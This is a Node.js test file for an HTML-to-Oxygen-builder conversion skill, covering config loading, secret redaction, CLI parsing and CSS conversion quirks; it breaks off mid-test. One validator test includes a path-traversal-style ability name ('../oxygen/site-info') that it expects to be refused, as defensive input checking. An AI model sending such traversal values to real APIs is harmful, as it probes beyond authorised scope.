#!/usr/bin/env node
'use strict';

const assert = require('assert');
const fs = require('fs');
const http = require('http');
const os = require('os');
const path = require('path');
const { spawn, spawnSync } = require('child_process');

const REPO_ROOT = path.resolve(__dirname, '..', '..');
const SKILL_DIR = path.join(REPO_ROOT, 'skills', 'oxygen-builder');
const SCRIPTS_DIR = path.join(SKILL_DIR, 'scripts');

const shared = require(path.join(SCRIPTS_DIR, 'shared.cjs'));
const oxy = require(path.join(SCRIPTS_DIR, 'oxy.cjs'));
const convert = require(path.join(SCRIPTS_DIR, 'convert.cjs'));
const cleanup = require(path.join(SCRIPTS_DIR, 'cleanup.cjs'));
const build = require(path.join(SCRIPTS_DIR, 'build.cjs'));
const verify = require(path.join(SCRIPTS_DIR, 'verify.cjs'));
const runner = require(path.join(SCRIPTS_DIR, 'run.cjs'));

let passed = 0;
let failed = 0;

async function test(name, fn) {
  try {
    await fn();
    passed += 1;
    console.log(`  PASS  ${name}`);
  } catch (err) {
    failed += 1;
    console.error(`  FAIL  ${name}`);
    console.error(`        ${err && err.stack ? err.stack : err}`);
  }
}

function makeTempDir(prefix = 'oxy-skill-test-') {
  return fs.mkdtempSync(path.join(os.tmpdir(), prefix));
}

function writeHtml(dir, name, html) {
  const p = path.join(dir, name);
  fs.writeFileSync(p, html, 'utf8');
  return p;
}

const SVG_LOGO_BLUE =
  'data:image/svg+xml,' +
  encodeURIComponent('<svg xmlns="http://www.w3.org/2000/svg" width="28" height="28" viewBox="0 0 28 28"><rect width="28" height="28" rx="6" fill="#2563eb"/><circle cx="14" cy="14" r="6" fill="#ffffff"/></svg>');

const SVG_LOGO_RED =
  'data:image/svg+xml,' +
  encodeURIComponent('<svg xmlns="http://www.w3.org/2000/svg" width="28" height="28" viewBox="0 0 28 28"><rect width="28" height="28" rx="6" fill="#dc2626"/><polygon points="14,5 23,23 5,23" fill="#ffffff"/></svg>');

const SVG_OXYGEN_PLACEHOLDER =
  'data:image/svg+xml,' +
  encodeURIComponent('<svg xmlns="http://www.w3.org/2000/svg" width="540" height="540" viewBox="0 0 140 140"><path fill="#cccccc" d="M0 0h140v140H0z"/></svg>');

async function runAll() {
  const tmp = makeTempDir();
  try {
    console.log('1. Skill manifest & structure checks');

    await test('SKILL.md frontmatter satisfies Agent Skills spec', () => {
      const skillMd = fs.readFileSync(path.join(SKILL_DIR, 'SKILL.md'), 'utf8');
      const m = skillMd.match(/^---\n([\s\S]*?)\n---\n/);
      assert(m, 'SKILL.md must start with YAML frontmatter');
      const fm = m[1];
      const nameM = fm.match(/^name:\s*(.+)$/m);
      const descM = fm.match(/^description:\s*(.+)$/m);
      assert(nameM && nameM[1].trim() === 'oxygen-builder', 'frontmatter name must equal folder name oxygen-builder');
      assert(descM && descM[1].trim().length > 20 && descM[1].trim().length < 1024, 'description must be non-empty and < 1024 chars');
      const lines = skillMd.trimEnd().split('\n').length;
      assert(lines <= 105, `SKILL.md should stay concise (<= 105 lines; got ${lines})`);
      assert(!skillMd.includes('/tmp/breakpoints.json'), 'SKILL.md must not recommend shared /tmp/breakpoints.json');
      assert(skillMd.includes('<out>/verify/'), 'SKILL.md must state that run.cjs writes screenshots/diffs to <out>/verify/');
      assert(skillMd.includes('--status publish'), 'SKILL.md must state default --status publish');
      assert(/defence in depth/i.test(skillMd) && /not.+sanitiser for hostile HTML/i.test(skillMd), 'SKILL.md must accurately describe active-content defence in depth');
      for (const ref of ['quirks.md', 'abilities.md', 'verification.md', 'troubleshooting.md']) {
        assert(fs.existsSync(path.join(SKILL_DIR, 'references', ref)), `missing references/${ref}`);
        assert(skillMd.includes(`references/${ref}`), `SKILL.md must link to references/${ref}`);
      }
      assert(!fs.existsSync(path.join(SCRIPTS_DIR, 'README.md')), 'scripts/README.md should not exist');
    });

    console.log('\n2. oxy.cjs, cleanup.cjs, build.cjs offline checks');

    await test('oxy.cjs parseEnvText handles comments, export, and quotes', () => {
      const parsed = oxy.parseEnvText([
        '# comment',
        'OXY_URL="https://example.test"',
        "export OXY_USER='editor'",
        'OXY_APP_PASSWORD=abcd efgh ijkl',
        'OXY_INSECURE=1',
      ].join('\n'));
      assert.strictEqual(parsed.OXY_URL, 'https://example.test');
      assert.strictEqual(parsed.OXY_USER, 'editor');
      assert.strictEqual(parsed.OXY_APP_PASSWORD, 'abcd efgh ijkl');
      assert.strictEqual(parsed.OXY_INSECURE, '1');
    });

    await test('oxy.cjs loadConfig reads env vars and defaults to strict TLS', () => {
      const cfg = oxy.loadConfig({}, {
        OXY_URL: 'https://site.example/',
        OXY_USER: 'admin',
        OXY_APP_PASSWORD: 'secret-pass-value',
      });
      assert.strictEqual(cfg.url, 'https://site.example');
      assert.strictEqual(cfg.user, 'admin');
      assert.strictEqual(cfg.insecure, false, 'TLS must be strict by default');
    });

    await test('oxy.cjs loadConfig reads --env-file and supports explicit --insecure opt-in', () => {
      const envPath = path.join(tmp, 'site.env');
      fs.writeFileSync(
        envPath,
        'OXY_URL=https://local.test\nOXY_USER=dev\nOXY_APP_PASSWORD=dummy-token-xyz\n',
        'utf8'
      );
      const cfgStrict = oxy.loadConfig({ envFile: envPath }, { OXY_URL: 'https://other.test' });
      assert.strictEqual(cfgStrict.url, 'https://local.test', '--env-file takes priority over inherited env');
      assert.strictEqual(cfgStrict.insecure, false);

      const cfgInsecure = oxy.loadConfig({ envFile: envPath, insecure: true }, {});
      assert.strictEqual(cfgInsecure.insecure, true);
    });

    await test('oxy.cjs loadConfig throws cleanly on missing credentials without leaking secrets', () => {
      let errMsg = '';
      try {
        oxy.loadConfig({}, { OXY_URL: 'https://x.test', OXY_APP_PASSWORD: 'super-secret-password' });
      } catch (err) {
        errMsg = err.message;
      }
      assert(errMsg.includes('OXY_USER'), 'should name missing OXY_USER');
      assert(!errMsg.includes('super-secret-password'), 'error must never echo password');
      assert.strictEqual(oxy.redactSecret('fail super-secret-password here', 'super-secret-password'), 'fail [REDACTED] here');
    });

    await test('oxy.cjs validateOxygenAbility restricts to oxygen/* namespace', () => {
      oxy.validateOxygenAbility('oxygen/html-to-page');
      oxy.validateOxygenAbility('oxygen/get-breakpoints');
      for (const bad of ['wp/v2/posts', 'core/site', 'oxygen/', 'oxygen/BadCaps', '../oxygen/site-info', '']) {
        assert.throws(() => oxy.validateOxygenAbility(bad), /Refused ability/);
      }
    });

    await test('oxy.cjs HTTP verb selection & PHP query encoding', () => {
      assert.strictEqual(oxy.chooseHttpMethod({ meta: { annotations: { readonly: true } } }), 'GET');
      assert.strictEqual(
        oxy.chooseHttpMethod({ meta: { annotations: { destructive: true, idempotent: true } } }),
        'DELETE'
      );
      assert.strictEqual(
        oxy.chooseHttpMethod({ meta: { annotations: { destructive: true, idempotent: null } } }),
        'POST'
      );
      assert.strictEqual(oxy.buildInputQueryString({}), '?input=');
      assert.strictEqual(
        oxy.buildInputQueryString({ ids: ['a', 'b'], include_properties: true }),
        '?input%5Bids%5D%5B0%5D=a&input%5Bids%5D%5B1%5D=b&input%5Binclude_properties%5D=true'
      );
    });

    await test('oxy.cjs CLI argument parsing & error handling (no network)', () => {
      const parsed = oxy.parseCliArgs(['run', 'oxygen/site-info', '{}', '--env-file', 'a.env', '--insecure', '--call-log=calls.jsonl']);
      assert.strictEqual(parsed.envFile, 'a.env');
      assert.strictEqual(parsed.insecure, true);
      assert.strictEqual(parsed.callLog, 'calls.jsonl');
      assert.deepStrictEqual(parsed.positionals, ['run', 'oxygen/site-info', '{}']);

      const badCmd = spawnSync(process.execPath, [path.join(SCRIPTS_DIR, 'oxy.cjs'), 'bogus'], { encoding: 'utf8' });
      assert.notStrictEqual(badCmd.status, 0);
      assert(badCmd.stderr.includes('Unknown subcommand'));

      const badAbility = spawnSync(process.execPath, [path.join(SCRIPTS_DIR, 'oxy.cjs'), 'schema', 'wp/posts'], { encoding: 'utf8' });
      assert.notStrictEqual(badAbility.status, 0);
      assert(badAbility.stderr.includes('Refused ability'));
    });

    await test('cleanup.cjs refuses empty/short/unterminated prefix and filters on class-name boundaries', () => {
      for (const bad of ['', '   ', 'a', '-', '.sd-', 'lp', 'sd-01', null, undefined]) {
        assert.throws(() => cleanup.validatePrefix(bad), /Refused/);
      }
      assert.strictEqual(cleanup.validatePrefix('sd-01-'), 'sd-01-');
      assert.strictEqual(cleanup.selectorMatchesPrefix({ name: 'sd-01-hero' }, 'sd-01-'), true);
      assert.strictEqual(cleanup.selectorMatchesPrefix({ name: '.sd-01-card:hover .sd-01-title' }, 'sd-01-'), true);
      assert.strictEqual(cleanup.selectorMatchesPrefix({ name: 'other-sd-01-hero' }, 'sd-01-'), false);
      assert.strictEqual(cleanup.selectorMatchesPrefix({ name: 'sd-01x-hero' }, 'sd-01-'), false);
      assert.strictEqual(cleanup.variableMatchesPrefix({ cssVariableName: 'sd-01-accent' }, 'sd-01-'), true);
      assert.strictEqual(cleanup.variableMatchesPrefix({ cssVariableName: 'other-sd-01-accent' }, 'sd-01-'), false);

      const cli = spawnSync(process.execPath, [path.join(SCRIPTS_DIR, 'cleanup.cjs'), '--prefix', ''], { encoding: 'utf8' });
      assert.notStrictEqual(cli.status, 0);
      assert(cli.stderr.includes('Refused'));

      const noDash = spawnSync(process.execPath, [path.join(SCRIPTS_DIR, 'cleanup.cjs'), '--prefix', 'lp'], { encoding: 'utf8' });
      assert.notStrictEqual(noDash.status, 0);
      assert(noDash.stderr.includes('must end with "-"'));
    });

    await test('build.cjs uses fragment.html exclusively (rejects JSON payload input) and supports --patch', () => {
      const args = build.parseArgs(['/tmp/out', '--title', 'Test Page', '--status', 'draft', '--insecure', '--patch', 'a.css', '--patch=b.css', '--force']);
      assert.strictEqual(args.inputPath, '/tmp/out');
      assert.strictEqual(args.title, 'Test Page');
      assert.strictEqual(args.status, 'draft');
      assert.strictEqual(args.insecure, true);
      assert.strictEqual(args.force, true);
      assert.deepStrictEqual(args.patchFiles, ['a.css', 'b.css']);
      assert.deepStrictEqual(build.extractRootChildIds({ root: { id: 1, children: [{ id: 100 }, { id: 105 }] } }), [100, 105]);
      assert.throws(() => build.parseArgs(['--in', '/tmp/out']), /Unknown option/);

      const artDir = path.join(tmp, 'art-precedence');
      fs.mkdirSync(artDir, { recursive: true });
      fs.writeFileSync(path.join(artDir, 'fragment.html'), '<style>.p-a{color:blue}</style><div class="p-a" data-oxy-skill-prefix="p-" data-oxy-skill-collection="col-a">Edited</div>', 'utf8');
      fs.writeFileSync(
        path.join(artDir, 'report.json'),
        JSON.stringify({ prefix: 'p-', collection: 'col-a', non_native_notes: ['note-1'] }),
        'utf8'
      );

      const loadedDir = build.loadConvertArtifact(artDir);
      assert(loadedDir.html.includes('Edited'));
      assert.strictEqual(loadedDir.report.prefix, 'p-');
      assert.strictEqual(loadedDir.report.collection, 'col-a');

      // Direct fragment.html path also discovers sibling report.json
      const loadedFrag = build.loadConvertArtifact(path.join(artDir, 'fragment.html'));
      assert(loadedFrag.html.includes('Edited'));
      assert.strictEqual(loadedFrag.report.prefix, 'p-');

      // Direct .json input is rejected (payload.json removed)
      const jsonFile = path.join(artDir, 'stale.json');
      fs.writeFileSync(jsonFile, '{"html":"<div>old</div>"}', 'utf8');
      assert.throws(() => build.loadConvertArtifact(jsonFile), /JSON payload input is no longer supported/);

      // applyCssPatch appends inside <style>
      const patched = build.applyCssPatch('<style>.a{color:red;}</style><div class="a">Hi</div>', '.a { color: green; }');
      assert(/\.a\{color:red;\}\n\.a \{ color: green; \}\n<\/style>/.test(patched), `unexpected patched output: ${patched}`);
    });

    await test('run.cjs parses arguments and validates required options cleanly (offline)', () => {
      const parsed = runner.parseArgs([
        'ref.html',
        '--prefix', 'lp-',
        '--title', 'Landing',
        '--out', '/tmp/lp',
        '--breakpoints', 'bp.json',
        '--mode', 'preserve',
        '--patch', 'p1.css',
        '--patch=p2.css',
        '--extra-widths', '814,510',
        '--env-file', 'site.env',
        '--insecure',
        '--no-verify',
      ]);
      assert.strictEqual(parsed.input, 'ref.html');
      assert.strictEqual(parsed.prefix, 'lp-');
      assert.strictEqual(parsed.title, 'Landing');
      assert.strictEqual(parsed.outDir, '/tmp/lp');
      assert.strictEqual(parsed.breakpointsFile, 'bp.json');
      assert.strictEqual(parsed.mode, 'preserve');
      assert.deepStrictEqual(parsed.patchFiles, ['p1.css', 'p2.css']);
      assert.deepStrictEqual(parsed.extraWidths, [814, 510]);
      assert.strictEqual(parsed.envFile, 'site.env');
      assert.strictEqual(parsed.insecure, true);
      assert.strictEqual(parsed.verify, false);

      const rebuildParsed = runner.parseArgs(['ref.html', '--prefix', 'lp-', '--post-id', '42', '--skip-convert', '--out', '/tmp/lp']);
      assert.strictEqual(rebuildParsed.postId, 42);
      assert.strictEqual(rebuildParsed.skipConvert, true);

      assert.throws(() => runner.parseArgs(['--mode', 'bogus']), /Invalid --mode/);
      assert.throws(() => runner.parseArgs(['--post-id', '0']), /Invalid --post-id/);
      assert.throws(() => runner.parseArgs(['--unknown-flag']), /Unknown option/);

      const helpRun = spawnSync(process.execPath, [path.join(SCRIPTS_DIR, 'run.cjs'), '--help'], { encoding: 'utf8' });
      assert.strictEqual(helpRun.status, 0);
      assert(helpRun.stderr.includes('--patch') && helpRun.stderr.includes('--post-id'));

      const missingTitle = spawnSync(process.execPath, [path.join(SCRIPTS_DIR, 'run.cjs'), 'ref.html', '--prefix', 'lp-'], { encoding: 'utf8' });
      assert.notStrictEqual(missingTitle.status, 0);
      assert(missingTitle.stderr.includes('--title') || missingTitle.stderr.includes('--post-id'));
    });

    console.log('\n3. convert.cjs quirk workaround tests (offline)');

    await test('Quirk 1: calc(1px) border width simplified to plain length', async () => {
      assert.strictEqual(convert.simplifyCalc('border-top-width: calc(1px); border-bottom-width: calc(2 * 1px);'), 'border-top-width: 1px; border-bottom-width: 2px;');
      const f = writeHtml(tmp, 'q1-calc.html', `<!doctype html><html><head><style>
        .box { border-top-width: calc(1px); border-top-style: solid; border-top-color: #333; padding: 12px; }
      </style></head><body><div class="box">Hello</div></body></html>`);
      const res = await convert.convertHtmlToOxygen({ input: f, prefix: 'q1-', mode: 'preserve', offline: true });
      assert(!/calc\(\s*1px\s*\)/.test(res.css), `calc(1px) should be simplified; got:\n${res.css}`);
      assert(/border-top(?:-width)?:\s*1px/.test(res.css), `expected plain 1px border width in:\n${res.css}`);
    });

    await test('Quirk 2: standalone border-color restated as full per-side shorthand', async () => {
      const f = writeHtml(tmp, 'q2-border.html', `<!doctype html><html><head><style>
        .btn { border: 2px solid #cbd5e1; padding: 8px 16px; }
        .btn:hover { border-color: #2563eb; }
      </style></head><body><a class="btn" href="/go">Go</a></body></html>`);
      const res = await convert.convertHtmlToOxygen({ input: f, prefix: 'q2-', mode: 'preserve', offline: true });
      assert(/\.q2-btn:hover\s*\{[^}]*border-top:\s*2px solid rgb\(37, 99, 235\)|border-top:\s*2px solid #2563eb/.test(res.css), `expected full per-side border shorthand in:\n${res.css}`);
      assert(res.report.quirks_applied.standalone_border_color_restated >= 1);
    });

    await test('Quirk 3: grid-column: auto expanded to auto / auto', async () => {
      assert.strictEqual(convert.fixGridAuto('grid-column: auto; grid-row: auto;'), 'grid-column: auto / auto; grid-row: auto / auto;');
      const f = writeHtml(tmp, 'q3-grid.html', `<!doctype html><html><head><style>
        .grid { display: grid; grid-template-columns: repeat(3, 1fr); }
        .wide { grid-column: span 2 / span 2; }
        @media (max-width: 767px) { .wide { grid-column: auto; } }
      </style></head><body><div class="grid"><div class="wide">A</div><div>B</div></div></body></html>`);
      const res = await convert.convertHtmlToOxygen({ input: f, prefix: 'q3-', mode: 'preserve', offline: true });
      assert(res.css.includes('grid-column: auto / auto'), `expected grid-column: auto / auto in:\n${res.css}`);
    });

    await test('Quirk 4: initial/unset/revert keywords concretized', async () => {
      const f = writeHtml(tmp, 'q4-reset.html', `<!doctype html><html><head><style>
        .panel { position: sticky; top: 20px; max-width: 400px; }
        @media (max-width: 767px) { .panel { position: initial; max-width: unset; top: revert; } }
      </style></head><body><aside class="panel">Sidebar</aside></body></html>`);
      const res = await convert.convertHtmlToOxygen({ input: f, prefix: 'q4-', mode: 'preserve', offline: true });
      assert(!/:\s*(initial|unset|revert)\s*;/.test(res.css), `no initial/unset/revert should survive:\n${res.css}`);
      assert(res.css.includes('position: static'), `expected concrete position: static in:\n${res.css}`);
      assert(res.css.includes('max-width: none'), `expected concrete max-width: none in:\n${res.css}`);
      assert(res.report.quirks_applied.reset_keywords_concretized >= 3);
    });

    await test('Quirk 5: font stack promotes only loaded webfonts; never promotes emoji or unloaded named fonts', async () => {
      // Loaded webfont promoted first
      assert.strictEqual(
        convert.normalizeFontFamily('ui-sans-serif, -apple-system, BlinkMacSystemFont, "Inter", sans-serif', ['Inter']),
        '"Inter", ui-sans-serif, -apple-system, BlinkMacSystemFont, sans-serif'
      );
      // System stack WITH Roboto loaded as webfont promotes Roboto
      assert.strictEqual(
        convert.normalizeFontFamily('-apple-system, BlinkMacSystemFont, "Segoe UI", Roboto, sans-serif', ['Roboto']),
        'Roboto, -apple-system, BlinkMacSystemFont, "Segoe UI", sans-serif'
      );
      // System stack WITHOUT loaded webfont resolves to generic (never promotes Roboto)
      assert.strictEqual(
        convert.normalizeFontFamily('-apple-system, BlinkMacSystemFont, "Segoe UI", Roboto, sans-serif', []),
        'sans-serif'
      );
      assert.strictEqual(
        convert.normalizeFontFamily('ui-sans-serif, system-ui, "Segoe UI", Roboto, Arial, sans-serif', []),
        'system-ui, sans-serif'
      );
      // Tailwind default stack never promotes Apple Color Emoji / Segoe UI Emoji
      assert.strictEqual(
        convert.normalizeFontFamily('ui-sans-serif, system-ui, sans-serif, "Apple Color Emoji", "Segoe UI Emoji", "Segoe UI Symbol", "Noto Color Emoji"', []),
        'system-ui, sans-serif'
      );
      // Mono & serif stacks without loaded webfonts resolve to generic keywords
      assert.strictEqual(
        convert.normalizeFontFamily('ui-monospace, Menlo, Monaco, Consolas, "Liberation Mono", monospace', []),
        'monospace'
      );
      assert.strictEqual(
        convert.normalizeFontFamily('ui-serif, Georgia, Cambria, "Times New Roman", Times, serif', []),
        'serif'
      );

      // Browser path (preserve): linked Google Font promoted
      const fWeb = writeHtml(tmp, 'q5-font-web.html', `<!doctype html><html><head>
        <link rel="stylesheet" href="https://fonts.googleapis.com/css2?family=DM+Sans:wght@400;700&display=swap">
        <style>body { font-family: ui-sans-serif, system-ui, "DM Sans", sans-serif; }</style>
      </head><body><p>Text</p></body></html>`);
      const resWeb = await convert.convertHtmlToOxygen({ input: fWeb, prefix: 'q5w-', mode: 'preserve', offline: true });
      assert(/font-family:\s*"DM Sans"/.test(resWeb.css), `expected "DM Sans" promoted first in:\n${resWeb.css}`);

      // Browser path (preserve): system stack without loaded webfont never emits Roboto (including in :root vars)
      const fSys = writeHtml(tmp, 'q5-font-sys.html', `<!doctype html><html><head><style>
        :root { --sans: -apple-system, BlinkMacSystemFont, "Segoe UI", Roboto, sans-serif; }
        body { font-family: var(--sans); }
        .direct { font-family: -apple-system, BlinkMacSystemFont, "Segoe UI", Roboto, sans-serif; }
      </style></head><body><p class="direct">System text</p></body></html>`);
      const resSys = await convert.convertHtmlToOxygen({ input: fSys, prefix: 'q5s-', mode: 'preserve', offline: true });
      assert(!/Roboto/i.test(resSys.css), `unloaded Roboto must not be emitted:\n${resSys.css}`);
      assert(resSys.css.includes('--q5s-sans: sans-serif;'), `expected :root font var resolved to sans-serif:\n${resSys.css}`);
      assert(resSys.report.font_stack_rewrites.length >= 1, 'report.font_stack_rewrites must list before/after');

      // Browser path (preserve): unloaded @font-face must not be promoted
      const fBrokenFace = writeHtml(tmp, 'q5-font-broken.html', `<!doctype html><html><head><style>
        @font-face { font-family: "BrokenWebFont"; src: url("http://127.0.0.1:1/missing.woff2"); }
        body { font-family: "BrokenWebFont", sans-serif; }
      </style></head><body><p>Fallback</p></body></html>`);
      const resBroken = await convert.convertHtmlToOxygen({ input: fBrokenFace, prefix: 'q5b-', mode: 'preserve', offline: true });
      assert(!/BrokenWebFont/i.test(resBroken.css), `unloaded @font-face must not be emitted:\n${resBroken.css}`);
      assert(/font-family:\s*sans-serif/.test(resBroken.css), `expected sans-serif fallback:\n${resBroken.css}`);

      // Browser path (merged + preserve): Tailwind emoji stack never promotes Apple Color Emoji
      const fEmoji = writeHtml(tmp, 'q5-font-emoji.html', `<!doctype html><html><head><style>
        :root { --tw-default-font: ui-sans-serif, system-ui, sans-serif, "Apple Color Emoji", "Segoe UI Emoji", "Segoe UI Symbol", "Noto Color Emoji"; }
        html { font-family: var(--tw-default-font); }
        .card { padding: 16px; }
      </style></head><body><div class="card"><p>Tailwind default</p></div></body></html>`);
      const resEmojiMerged = await convert.convertHtmlToOxygen({ input: fEmoji, prefix: 'q5em-', mode: 'merged', offline: true });
      assert(!/Apple Color Emoji/i.test(resEmojiMerged.css), `merged mode must not promote Apple Color Emoji:\n${resEmojiMerged.css}`);
      assert(/font-family:\s*system-ui,\s*sans-serif/.test(resEmojiMerged.css), `expected system-ui, sans-serif in merged:\n${resEmojiMerged.css}`);
      assert(resEmojiMerged.report.font_stack_rewrites.some((r) => /Apple Color Emoji/.test(r.from) && r.to === 'system-ui, sans-serif'));
    });

    await test('Quirk 6b: button and form-control/element UA defaults derived from computed styles', async () => {
      const f = writeHtml(tmp, 'q6b-ua-controls.html', `<!doctype html><html><head><style>
        body { font-family: sans-serif; font-size: 16px; line-height: 1.5; color: #1e293b; }
        .menu-btn { display: none; background: transparent; border: none; color: inherit; }
        @media (max-width: 767px) { .menu-btn { display: inline-flex; } }
        .padded-btn { padding: 12px 24px; background: #2563eb; color: #fff; border: none; }
      </style></head><body>
        <button class="menu-btn">Menu</button>
        <button class="plain-btn">Plain</button>
        <button class="padded-btn">CTA</button>
        <input class="inp" type="text" placeholder="Email">
        <select class="sel"><option>One</option></select>
        <textarea class="ta">Note</textarea>
        <table><tr><th>Head</th><td>Cell</td></tr></table>
        <hr>
        <blockquote>Quote</blockquote>
        <figure>Fig</figure>
        <details><summary>More</summary><p>Detail</p></details>
      </body></html>`);
      const res = await convert.convertHtmlToOxygen({ input: f, prefix: 'q6b-', mode: 'preserve', offline: true });
      // Responsive menu button (no authored padding, hidden on desktop) must get UA 1px 6px padding
      assert(/q6b-ua-button[^{]*\{[^}]*padding-top:\s*1px/.test(res.css) && /q6b-ua-button[^{]*\{[^}]*padding-left:\s*6px/.test(res.css), `expected button UA padding 1px 6px in:\n${res.css}`);
      // Plain unstyled button must also restate UA border and background-color
      assert(/q6b-ua-button[^{]*\{[^}]*background-color:\s*rgb\(239,\s*239,\s*239\)/.test(res.css), `expected plain button UA background in:\n${res.css}`);
      assert(/q6b-ua-button[^{]*\{[^}]*border:\s*2px outset/.test(res.css), `expected plain button UA border in:\n${res.css}`);
      // Input, textarea, table cells, hr, blockquote, figure, summary UA defaults restated
      assert(/q6b-ua-input[^{]*\{[^}]*padding-left:\s*2px/.test(res.css), `expected input UA padding in:\n${res.css}`);
      assert(/q6b-ua-textarea[^{]*\{[^}]*padding-top:\s*2px/.test(res.css), `expected textarea UA padding in:\n${res.css}`);
      assert(/q6b-ua-td[^{]*\{[^}]*padding-top:\s*1px/.test(res.css), `expected td UA padding in:\n${res.css}`);
      assert(/q6b-ua-th[^{]*\{[^}]*text-align:\s*center/.test(res.css), `expected th UA text-align in:\n${res.css}`);
      assert(/q6b-ua-hr[^{]*\{[^}]*border:\s*1px inset/.test(res.css), `expected hr UA border in:\n${res.css}`);
      assert(/q6b-ua-blockquote[^{]*\{[^}]*margin-inline-start:\s*40px/.test(res.css), `expected blockquote UA margin in:\n${res.css}`);
      assert(/q6b-ua-figure[^{]*\{[^}]*margin-inline-start:\s*40px/.test(res.css), `expected figure UA margin in:\n${res.css}`);
      assert(/q6b-ua-summary[^{]*\{[^}]*display:\s*list-item/.test(res.css), `expected summary UA display in:\n${res.css}`);
      assert(/q6b-ua-input[^{]*\{[^}]*box-sizing:\s*content-box/.test(res.css), `expected input UA box-sizing in:\n${res.css}`);

      // Bare unstyled HTML page must restate browser body UA font-family (serif) and 8px margin
      const fBare = writeHtml(tmp, 'q6b-bare-body.html', `<!doctype html><html><body><h2>Bare</h2><button>Go</button></body></html>`);
      const resBare = await convert.convertHtmlToOxygen({ input: fBare, prefix: 'q6bb-', mode: 'preserve', offline: true });
      assert(/\.q6bb-page\s*\{[^}]*font-family:\s*serif/.test(resBare.css), `bare body must restate serif UA font:\n${resBare.css}`);
      assert(/\.q6bb-page\s*\{[^}]*margin-top:\s*8px/.test(resBare.css), `bare body must restate 8px UA margin:\n${resBare.css}`);

      // Styled button with explicit padding should not inherit a conflicting UA padding override
      const paddedClassMatch = res.html.match(/class="([^"]*q6b-padded-btn[^"]*)"/);
      assert(paddedClassMatch, 'padded-btn must be present');

      // Merged mode (non-Tailwind min-width CSS) must also restate button UA padding
      const fMerged = writeHtml(tmp, 'q6b-ua-merged.html', `<!doctype html><html><head><style>
        .mbtn { background: none; border: none; }
        @media (min-width: 768px) { .mbtn { display: none; } }
      </style></head><body><button class="mbtn">Menu</button></body></html>`);
      const resMerged = await convert.convertHtmlToOxygen({ input: fMerged, prefix: 'q6bm-', mode: 'auto', offline: true });
      assert.strictEqual(resMerged.report.mode, 'merged');
      assert(/padding:\s*1px 6px|padding-left:\s*6px/.test(resMerged.css), `merged mode must restate un-authored button padding:\n${resMerged.css}`);
      assert(!/@media \(max-width: 1119px\)/.test(resMerged.css), `merged mode must not emit spurious 1119px reset:\n${resMerged.css}`);
    });

    await test('Quirk 6: h1-h6 line-height and UA defaults restated', async () => {
      const f = writeHtml(tmp, 'q6-ua.html', `<!doctype html><html><head><style>
        body { line-height: 1.6; font-size: 16px; }
        .sub { color: #334155; }
      </style></head><body><h1>Title</h1><p class="sub">Paragraph</p></body></html>`);
      const res = await convert.convertHtmlToOxygen({ input: f, prefix: 'q6-', mode: 'preserve', offline: true });
      assert(/q6-ua-h1[^{]*\{[^}]*line-height:\s*inherit/.test(res.css), `expected h1 line-height restated in:\n${res.css}`);
      assert(/q6-ua-p[^{]*\{[^}]*margin-top:\s*1em/.test(res.css), `expected p UA margin restated in:\n${res.css}`);
    });

    await test('Quirk 7: layout props next to display:none moved to showing breakpoint', async () => {
      const f = writeHtml(tmp, 'q7-none.html', `<!doctype html><html><head><style>
        .burger { display: none; align-items: center; justify-content: center; gap: 8px; width: 40px; height: 40px; }
        @media (max-width: 767px) { .burger { display: inline-flex; } }
      </style></head><body><button class="burger">Menu</button></body></html>`);
      const res = await convert.convertHtmlToOxygen({ input: f, prefix: 'q7-', mode: 'preserve', offline: true });
      const baseMatch = res.css.match(/\.q7-burger\s*\{([^}]*)\}/);
      assert(baseMatch && !/align-items|justify-content|gap/.test(baseMatch[1]), `layout props must be removed from display:none base rule:\n${res.css}`);
      const mqMatch = res.css.match(/@media \(max-width: 767px\)\s*\{[\s\S]*?\.q7-burger\s*\{([^}]*)\}/);
      assert(mqMatch && /align-items:\s*center/.test(mqMatch[1]) && /justify-content:\s*center/.test(mqMatch[1]), `layout props must move to showing breakpoint:\n${res.css}`);
      assert(res.report.quirks_applied.display_none_layout_moved >= 1);
    });

    await test('Quirk 8: per-selector @media cascade inversion gets late fix class', async () => {
      const f = writeHtml(tmp, 'q8-cascade.html', `<!doctype html><html><head><style>
        .grid { display: grid; grid-template-columns: 1fr 1fr 1fr; }
        .featured { grid-template-columns: 2fr 1fr; }
        @media (max-width: 767px) { .grid { grid-template-columns: 1fr; } }
      </style></head><body><div class="grid featured"><div>A</div><div>B</div></div></body></html>`);
      const res = await convert.convertHtmlToOxygen({ input: f, prefix: 'q8-', mode: 'preserve', offline: true });
      assert(res.report.quirks_applied.cascade_fixes_added >= 1, `expected cascade fix class; got:\n${res.css}`);
      assert(res.html.includes('q8-fix-1'), 'element must receive q8-fix-1 class');
      assert(res.css.includes('.q8-fix-1 { }'), 'fix class must emit empty base placeholder last');
      assert(/@media \(max-width: 767px\)[\s\S]*\.q8-fix-1\s*\{[^}]*grid-template-columns:\s*1fr/.test(res.css));
    });

    await test('Quirk 9: custom --breakpoints JSON mapped verbatim & print dropped', async () => {
      const bpFile = path.join(tmp, 'custom-bp.json');
      fs.writeFileSync(bpFile, JSON.stringify({
        breakpoints: [
          { id: 'breakpoint_base', label: 'Desktop', minWidth: null, maxWidth: null, mediaQuery: null },
          { id: 'breakpoint_custom_mid', label: 'Mid', minWidth: null, maxWidth: 899, mediaQuery: '@media (max-width: 899px)' },
          { id: 'breakpoint_custom_sm', label: 'Small', minWidth: null, maxWidth: 519, mediaQuery: '@media (max-width: 519px)' },
        ],
      }));
      const f = writeHtml(tmp, 'q9-bp.html', `<!doctype html><html><head><style>
        .box { width: 900px; }
        @media (max-width: 880px) { .box { width: 100%; } }
        @media print { .box { display: none; } }
      </style></head><body><div class="box">B</div></body></html>`);
      const res = await convert.convertHtmlToOxygen({ input: f, prefix: 'q9-', breakpointsFile: bpFile, mode: 'preserve', offline: true });
      assert(res.css.includes('@media (max-width: 899px)'), `expected custom breakpoint query in:\n${res.css}`);
      assert(!res.css.includes('@media print'), 'print query should be dropped');
      assert(res.report.dropped_media.some((m) => m.includes('print')));
      assert(res.report.breakpoint_remaps.some((r) => r.original_query.includes('880px') && r.oxygen_media_query === '@media (max-width: 899px)' && r.diff_range_px[0] === 881 && r.diff_range_px[1] === 899));
    });

    await test('Quirk 9b: breakpoint remaps reported in report.json (preserve + merged) and warned on stderr', async () => {
      const fPres = writeHtml(tmp, 'q9b-pres.html', `<!doctype html><html><head><style>
        .box { width: 100%; background: #e2e8f0; }
        @media (max-width: 860px) { .box { background: #ef4444; } }
        @media (max-width: 767px) { .box { padding: 8px; } }
        @media (max-width: 540px) { .box { background: #22c55e; } }
      </style></head><body><div class="box">B</div></body></html>`);
